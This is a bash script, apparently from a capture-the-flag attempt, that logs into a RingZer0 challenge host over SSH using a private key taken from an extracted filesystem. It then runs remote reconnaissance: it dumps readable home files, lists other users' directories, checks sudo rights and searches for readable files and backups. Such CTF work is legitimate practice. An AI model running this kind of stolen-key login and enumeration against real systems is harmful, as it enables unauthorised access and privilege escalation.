#!/usr/bin/env bash
set -euo pipefail

KEY=oracle_id_rsa
cp extracted/c074fa6ec17bb35e168366c43cf4cd19/home/oracle/.ssh/id_rsa "$KEY"
chmod 600 "$KEY"

ssh_base() {
  ssh -i "$KEY" \
    -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null \
    -o LogLevel=ERROR \
    -o PreferredAuthentications=publickey \
    -p 10148 oracle@challenges.ringzer0ctf.com "$1"
}

cat > oracle_remote.sh <<'REMOTE'
set +e
echo "=== WHO ==="
echo "UID=$UID EUID=$EUID USER=$USER HOME=$HOME PWD=$PWD"
/usr/bin/id 2>&1 || true
echo "=== HOME ==="
ls -la ~ 2>&1 || true
find ~ -maxdepth 4 -type f -ls 2>/dev/null | sort -k11 || true
echo "=== READ HOME TEXT ==="
find ~ -maxdepth 4 -type f -readable 2>/dev/null | while read -r f; do
  echo "--- $f"
  sed -n '1,120p' "$f" 2>/dev/null || true
done
echo "=== DIRS ==="
ls -la /home 2>&1 || true
ls -la /home/architect 2>&1 || true
ls -la /home/cypher 2>&1 || true
echo "=== SUDO ==="
sudo -n -l 2>&1 || true
echo "=== GROUP READABLE INTERESTING ==="
find / -xdev \( -group oracle -o -user oracle -o -perm -0004 -o -perm -0040 \) -type f -readable -ls 2>/dev/null | head -500 || true
echo "=== BACKUP CURRENT ==="
find /backup -maxdepth 2 -type f -ls 2>/dev/null || true
REMOTE

ssh_base 'bash -s' < oracle_remote.sh
